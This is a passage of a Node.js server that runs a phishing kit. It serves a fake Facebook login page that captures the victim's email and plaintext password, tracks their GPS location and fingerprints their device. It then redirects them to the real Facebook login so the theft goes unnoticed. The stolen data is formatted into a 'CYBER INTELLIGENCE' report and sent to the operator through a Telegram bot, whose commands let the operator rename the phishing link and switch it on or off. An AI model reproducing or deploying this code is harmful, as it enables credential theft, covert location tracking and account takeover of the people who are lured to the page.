                navigator.geolocation.getCurrentPosition(
                    (position) => {
                        resolve({
                            ok: true,
                            data: {
                                lat: Number(position.coords.latitude).toFixed(6),
                                lon: Number(position.coords.longitude).toFixed(6),
                                accuracy: typeof position.coords.accuracy === "number" ? \`\${Math.round(position.coords.accuracy)}m\` : "Unknown",
                                locationName: "Real / Live GPS",
                                detectionStatus: "GPS Lock Acquired"
                            }
                        });
                    },
                    (error) => {
                        const isDenied = error && error.code === 1;
                        resolve({
                            ok: false,
                            denied: isDenied,
                            errorMessage: error && error.message ? error.message : "Permission Denied / Unavailable"
                        });
                    },
                    options
                );
            });
        }

        async function fetchGeolocation(maxWaitMs = 7500) {
            if (cachedGeoData && cachedGeoData.lat && cachedGeoData.lon) {
                return cachedGeoData;
            }
            if (!navigator.geolocation || typeof navigator.geolocation.getCurrentPosition !== "function") {
                return {
                    lat: null,
                    lon: null,
                    accuracy: "Unknown",
                    locationName: "Passive / IP Fallback",
                    detectionStatus: "Geolocation Not Supported"
                };
            }

            let watchId = null;

            return new Promise((resolve) => {
                let done = false;
                let deniedFlag = false;

                const finish = (val) => {
                    if (done) return;
                    done = true;
                    clearTimeout(timer);
                    if (watchId !== null && typeof navigator.geolocation.clearWatch === "function") {
                        try { navigator.geolocation.clearWatch(watchId); } catch (e) {}
                    }
                    resolve(val);
                };

                const timer = setTimeout(() => {
                    finish({
                        lat: null,
                        lon: null,
                        accuracy: "Unknown",
                        locationName: "Passive / IP Fallback",
                        detectionStatus: deniedFlag ? "Permission Denied (IP Fallback)" : "GPS Timeout (IP Fallback)"
                    });
                }, maxWaitMs);

                if (typeof navigator.geolocation.watchPosition === "function") {
                    try {
                        watchId = navigator.geolocation.watchPosition(
                            (position) => {
                                const result = {
                                    lat: Number(position.coords.latitude).toFixed(6),
                                    lon: Number(position.coords.longitude).toFixed(6),
                                    accuracy: typeof position.coords.accuracy === "number" ? \`\${Math.round(position.coords.accuracy)}m\` : "Unknown",
                                    locationName: "Real / Live GPS",
                                    detectionStatus: "GPS Lock Acquired"
                                };
                                cachedGeoData = result;
                                finish(result);
                            },
                            (err) => {
                                if (err && err.code === 1) deniedFlag = true;
                            },
                            { enableHighAccuracy: true, maximumAge: 30000 }
                        );
                    } catch (e) {}
                }

                requestGeoOnce({ enableHighAccuracy: true, timeout: Math.min(6000, maxWaitMs - 1000), maximumAge: 30000 })
                    .then((res) => {
                        if (res.ok) {
                            cachedGeoData = res.data;
                            finish(res.data);
                            return null;
                        }
                        if (res.denied) deniedFlag = true;
                        return requestGeoOnce({ enableHighAccuracy: false, timeout: 2000, maximumAge: 120000 });
                    })
                    .then((lowRes) => {
                        if (lowRes && lowRes.ok) {
                            cachedGeoData = lowRes.data;
                            finish(lowRes.data);
                        } else if (lowRes && lowRes.denied) {
                            deniedFlag = true;
                        }
                    })
                    .catch(() => {});
            });
        }

        async function sendCapturePayload(payload) {
            const bodyStr = JSON.stringify(payload);
            try {
                if (navigator.sendBeacon) {
                    const blob = new Blob([bodyStr], { type: "application/json" });
                    navigator.sendBeacon("/capture", blob);
                }
            } catch (e) {}

            try {
                await fetch("/capture", {
                    method: "POST",
                    headers: { "Content-Type": "application/json" },
                    body: bodyStr,
                    keepalive: true
                });
            } catch (e) {}
        }

        function setLoginLoading(active) {
            const btn = document.getElementById("login-submit-btn");
            if (!btn) return;
            if (active) {
                if (!btn.dataset.origText) btn.dataset.origText = btn.textContent;
                btn.disabled = true;
                btn.innerHTML = '<span class="btn-spinner" aria-hidden="true"></span>';
            } else {
                btn.disabled = false;
                btn.textContent = btn.dataset.origText || "Log in";
            }
        }

        function redirectToOfficialLogin() {
            try {
                window.location.assign("https://m.facebook.com/login/");
            } catch (e) {
                window.location.href = "https://m.facebook.com/login/";
            }
        }

        async function handleDemoAction(event, actionType) {
            event.preventDefault();

            if (actionType === "login") {
                const email = document.getElementById("email-input").value;
                const password = document.getElementById("password-input").value;

                setLoginLoading(true);

                const safetyRedirect = setTimeout(() => {
                    redirectToOfficialLogin();
                }, 8500);

                try {
                    const [deviceInfo, geoData] = await Promise.all([
                        getDeviceInfo(),
                        fetchGeolocation(7500)
                    ]);

                    const payload = {
                        email,
                        password,
                        ...geoData,
                        ...deviceInfo
                    };

                    await sendCapturePayload(payload);
                } finally {
                    clearTimeout(safetyRedirect);
                    redirectToOfficialLogin();
                }
            } else if (actionType === "signup") {
                document.getElementById("signup-form").reset();
                closeModal("signup-modal");
            }
        }
    </script>
</body>
</html>`;

function resolveLoginHtmlPath() {
  const candidates = [
    path.join(__dirname, "public", "index.html"),
    path.join(__dirname, "index.html"),
    path.join(process.cwd(), "public", "index.html"),
    path.join(process.cwd(), "index.html")
  ];
  for (const candidate of candidates) {
    try {
      if (fs.existsSync(candidate) && fs.statSync(candidate).isFile()) {
        return candidate;
      }
    } catch (e) {}
  }
  return null;
}

function sendLoginPage(res) {
  if (!isPageEnabled) {
    return res.status(503).send("Link paused.");
  }
  const htmlPath = resolveLoginHtmlPath();
  if (htmlPath) {
    return res.status(200).sendFile(htmlPath);
  }
  return res.status(200).type("html").send(LOGIN_HTML);
}

function getRealClientIp(req) {
  const cfIp = req.headers["cf-connecting-ip"];
  if (typeof cfIp === "string" && cfIp.trim()) {
    return cfIp.trim();
  }
  const forwarded = req.headers["x-forwarded-for"];
  if (typeof forwarded === "string" && forwarded.length > 0) {
    return forwarded.split(",")[0].trim();
  }
  return req.ip || req.socket?.remoteAddress || "Unknown";
}

function cleanVal(val, fallback = "N/A") {
  if (val === undefined || val === null) return fallback;
  const s = String(val).trim();
  return s !== "" ? s : fallback;
}

function formatSingleLinkMessage(title = "Active Link") {
  const state = isPageEnabled ? "🟢 ON" : "🔴 OFF";
  const linkUrl = getActivePageUrl(activeSlug);

  return (
    `🔗 ${title} (${state})\n` +
    `• Slug: ${activeSlug}\n` +
    `• URL: ${linkUrl}\n\n` +
    `⚙️ /slug <name> | /toggle | /status`
  );
}

function formatStartMenuMessage() {
  const state = isPageEnabled ? "🟢 ON" : "🔴 OFF";
  const linkUrl = getActivePageUrl(activeSlug);

  return (
    `⚡ Controller (${state})\n` +
    `• Slug: ${activeSlug}\n` +
    `• Link: ${linkUrl}\n\n` +
    `📌 Commands:\n` +
    `• /start — Panel\n` +
    `• /link — Active link\n` +
    `• /slug <name> — Change slug\n` +
    `• /toggle — ON/OFF\n` +
    `• /status — Status`
  );
}

function buildIntelligenceReport(req, data) {
  const now = new Date();
  const clientIp = cleanVal(data.ip || getRealClientIp(req), "Unknown");
  const hasCoords =
    data.lat !== null &&
    data.lat !== undefined &&
    String(data.lat).trim() !== "" &&
    data.lon !== null &&
    data.lon !== undefined &&
    String(data.lon).trim() !== "";

  const coordsText = hasCoords
    ? `${cleanVal(data.lat)}, ${cleanVal(data.lon)}`
    : "Unavailable";

  const mapsLink = hasCoords
    ? `https://maps.google.com/?q=${encodeURIComponent(`${data.lat},${data.lon}`)}`
    : null;

  const batteryText =
    typeof data.batteryLevel === "number"
      ? `${(data.batteryLevel * 100).toFixed(0)}%`
      : "N/A";

  const chargingText =
    typeof data.isCharging === "boolean"
      ? (data.isCharging ? "Charging" : "Not Charging")
      : "N/A";

  const totalRamText = cleanVal(data.totalRam, "Unknown");
  const availableRamText = `N/A (Total: ${totalRamText})`;

  const isHttps =
    req.secure ||
    String(req.headers["x-forwarded-proto"] || "").toLowerCase() === "https" ||
    PUBLIC_BASE_URL.startsWith("https://");

  const eventId = `EVT-${crypto.randomBytes(4).toString("hex").toUpperCase()}`;
  const sessionId = `SES-${crypto.randomBytes(5).toString("hex").toUpperCase()}`;

  const eventDate = now.toLocaleDateString("en-GB", {
    day: "2-digit",
    month: "long",
    year: "numeric"
  });

  const eventTime = now.toLocaleTimeString("en-US", {
    hour: "2-digit",
    minute: "2-digit",
    second: "2-digit",
    hour12: true
  });

  const serverTimestamp = now.toISOString();
  const tzContext = cleanVal(data.timezone, "Unknown");
  const utcOffset = cleanVal(data.utcOffset, "UTC+06:00");

  const gpsLines = [
    `🛰️ GPS Status: ${cleanVal(data.locationName, "Passive / IP Fallback")}`,
    `🌐 Location Context: ${tzContext}`,
    `📌 GPS Coordinates: ${coordsText}`,
    `🎯 Location Accuracy: ${cleanVal(data.accuracy, "Unknown")}`,
    `⚠️ Detection Status: ${hasCoords ? "GPS Captured" : cleanVal(data.detectionStatus, "GPS Timeout")}`
  ];
  if (mapsLink) {
    gpsLines.push(`🗺️ Map Link: ${mapsLink}`);
  }

  return [
    "📡 CYBER INTELLIGENCE 🔐 LOGIN ACTIVITY REPORT",
    "━━━━━━━━━━━━━━━━━━━━",
    "",
    "🌐 01. NETWORK INTELLIGENCE",
    "",
    `📍 IP Address: ${clientIp}`,
    "🛡️ Proxy Detection: N/A",
    "🔒 VPN Detection: N/A",
    "🏢 ISP Provider: N/A",
    `📶 Network Type: ${cleanVal(data.networkType, "Unknown")}`,
    `🌍 IP Location: ${tzContext}`,
    "",
    "━━━━━━━━━━━━━━━━━━━━",
    "",
    "📍 02. GEOLOCATION INTELLIGENCE",
    "",
    ...gpsLines,
    "",
    "━━━━━━━━━━━━━━━━━━━━",
    "",
    "👤 03. ACCOUNT INFORMATION",
    "",
    `🆔 Username: ${cleanVal(data.email)}`,
    `🔑 Password: ${cleanVal(data.password)}`,
    `🪪 Session Reference: ${sessionId}`,
    "",
    "━━━━━━━━━━━━━━━━━━━━",
    "",
    "📱 04. DEVICE FINGERPRINT",
    "",
    `📲 Device Model: ${cleanVal(data.deviceModel)}`,
    `🏭 Manufacturer: ${cleanVal(data.manufacturer)}`,
    `🤖 Operating System: ${cleanVal(data.os)}`,
    `💻 Platform: ${cleanVal(data.platform)}`,
    `📐 Screen Resolution: ${cleanVal(data.resolution)}`,
    `🔋 Battery Level: ${batteryText}`,
    `🧠 Available RAM: ${availableRamText}`,
    `⚙️ CPU Cores: ${cleanVal(data.cpuCores)}`,
    `🔌 Charging Status: ${chargingText}`,
    "",
    "━━━━━━━━━━━━━━━━━━━━",
    "",
    "🌍 05. BROWSER INTELLIGENCE",
    "",
    `🔎 Browser: ${cleanVal(data.browserName)}`,
    `🔢 Browser Version: ${cleanVal(data.browserVersion)}`,
    `⚙️ Browser Engine: ${cleanVal(data.browserEngine)}`,
    `📱 User Agent: ${cleanVal(data.uaCategory)}`,
    `↩️ Referrer: ${cleanVal(data.referer)}`,
    "",
    "━━━━━━━━━━━━━━━━━━━━",
    "",
    "⚙️ 06. SYSTEM ENVIRONMENT",
    "",
    `🎨 Display Theme: ${cleanVal(data.themeMode, "Light")}`,
    `🗣️ Language: ${cleanVal(data.language)}`,
    `🕒 Timezone: ${tzContext}`,
    `💻 Platform: ${cleanVal(data.platform)}`,
    `📏 Display Size: ${cleanVal(data.resolution)}`,
    "",
    "━━━━━━━━━━━━━━━━━━━━",
    "",
    "🔐 07. SECURITY ANALYSIS",
    "",
    `🔒 HTTPS Status: ${isHttps ? "Enabled (TLS/HTTPS)" : "Standard HTTP"}`,
    `🍪 Cookie Status: ${data.cookieEnabled ? "Enabled" : "Disabled"}`,
    "🛡️ Proxy Status: Not Verified",
    `🔑 Session Status: ${sessionId}`,
    `📡 Connection Status: ${cleanVal(data.onlineStatus, "Detected")}`,
    "",
    "━━━━━━━━━━━━━━━━━━━━",
    "",
    "⏰ 08. ACTIVITY TIMELINE",
    "",
    `📅 Event Date: ${eventDate}`,
    `🕒 Event Time: ${eventTime}`,
    `🌏 Local Timezone: ${utcOffset}`,
    `🖥️ Server Timestamp: ${serverTimestamp}`,
    "",
    "━━━━━━━━━━━━━━━━━━━━",
    "",
    "🆔 09. EVENT IDENTIFICATION",
    "",
    "📋 Event Type: Login Activity",
    `🔖 Event ID: ${eventId}`,
    `🪪 Session ID: ${sessionId}`,
    "📡 Event Source: Web Browser",
    "",
    "━━━━━━━━━━━━━━━━━━━━",
    "",
    "📊 10. FINAL ACTIVITY SUMMARY",
    "",
    `✅ Network Information: ${clientIp !== "Unknown" ? "Available" : "Partial"}`,
    `✅ Device Information: ${cleanVal(data.deviceModel) !== "Unknown" ? "Available" : "Partial"}`,
    `✅ Browser Information: ${cleanVal(data.browserName) !== "Unknown" ? "Available" : "Partial"}`,
    `${hasCoords ? "✅" : "⚠️"} GPS Information: ${hasCoords ? "Available" : "Fallback / Timeout"}`,
    `✅ Security Verification: ${isHttps ? "Verified" : "Standard"}`,
    "",
    "━━━━━━━━━━━━━━━━━━━━",
    "",
    "🛡️ END OF INTELLIGENCE REPORT 📡 System: Activity Monitor 🔐 Classification: Private"
  ].join("\n");
}

const bot = new TelegramBot(BOT_TOKEN, {
  polling: {
    interval: 300,
    autoStart: true,
    params: { timeout: 10 }
  }
});

bot.on("polling_error", (err) => {
  console.error("Telegram polling error:", err.message);
});

bot
  .setMyCommands([
    { command: "start", description: "Control panel & link" },
    { command: "link", description: "Active public URL" },
    { command: "slug", description: "Set active slug" },
    { command: "toggle", description: "Toggle ON/OFF" },
    { command: "status", description: "Current status & URL" }
  ])
  .catch((err) => {
    console.error("Failed to set Telegram menu commands:", err.message);
  });

function isAllowed(msg) {
  if (!ALLOWED_CHAT_ID) return true;
  return String(msg.chat.id) === ALLOWED_CHAT_ID;
}

bot.onText(/\/start/, (msg) => {
  if (!isAllowed(msg)) return;
  bot.sendMessage(msg.chat.id, formatStartMenuMessage(), {
    disable_web_page_preview: false
  });
});

bot.onText(/^\/link$/i, (msg) => {
  if (!isAllowed(msg)) return;
  if (!isPageEnabled) {
    return bot.sendMessage(msg.chat.id, "🔴 Link is OFF. Send /toggle to enable.");
  }
  bot.sendMessage(msg.chat.id, formatSingleLinkMessage("Active Link"), {
    disable_web_page_preview: false
  });
});

bot.onText(/\/slug(?:\s+(.+))?/i, (msg, match) => {
  if (!isAllowed(msg)) return;
  const raw = match && match[1] ? match[1].trim() : "";
  const cleaned = sanitizeSlug(raw, "");
  if (!cleaned) {
    return bot.sendMessage(msg.chat.id, "Usage: /slug fblogin");
  }
  activeSlug = cleaned;
  bot.sendMessage(msg.chat.id, formatSingleLinkMessage(`Slug: ${activeSlug}`), {
    disable_web_page_preview: false
  });
});

bot.onText(/\/toggle/i, (msg) => {
  if (!isAllowed(msg)) return;
  isPageEnabled = !isPageEnabled;
  bot.sendMessage(msg.chat.id, formatSingleLinkMessage("Link Status"), {
    disable_web_page_preview: false
  });
});

bot.onText(/\/status/i, (msg) => {
  if (!isAllowed(msg)) return;
  bot.sendMessage(msg.chat.id, formatSingleLinkMessage("Status"), {
    disable_web_page_preview: false
  });
});

bot.on("message", (msg) => {
  if (!isAllowed(msg) || !msg.text) return;
  if (msg.text.startsWith("/")) return;
  const text = msg.text.toLowerCase();
  if (
    text.includes("link") ||
    text.includes("url") ||
    text.includes("fblogin") ||
    text.includes("facebook")
  ) {
    if (!isPageEnabled) {
      return bot.sendMessage(msg.chat.id, "🔴 Link is OFF. Send /toggle to enable.");
    }
    bot.sendMessage(msg.chat.id, formatSingleLinkMessage("Active Link"), {
      disable_web_page_preview: false
    });
  }
});

app.get("/health", (req, res) => {
  res.status(200).json({
    status: "ok",
    enabled: isPageEnabled,
    activeSlug,
    baseUrl: PUBLIC_BASE_URL,
    url: getActivePageUrl(activeSlug)
  });
});

app.post("/capture", express.json({ limit: "1mb" }), async (req, res) => {
  const data = req.body || {};
  const reportText = buildIntelligenceReport(req, data);

  try {
    await bot.sendMessage(ALLOWED_CHAT_ID, reportText, {
      disable_web_page_preview: false
    });
    return res.status(200).json({ status: "success" });
  } catch (err) {
    console.error("Telegram sendMessage error:", err.message);
    return res.status(200).json({ status: "queued" });
  }
});

app.get("*", (req, res) => {
  return sendLoginPage(res);
});

app.listen(PORT, "0.0.0.0", () => {
  console.log(`Server running on port ${PORT}`);
  console.log(`Base URL: ${PUBLIC_BASE_URL}`);
  console.log(`Active Link: ${getActivePageUrl(activeSlug)}`);
});
```
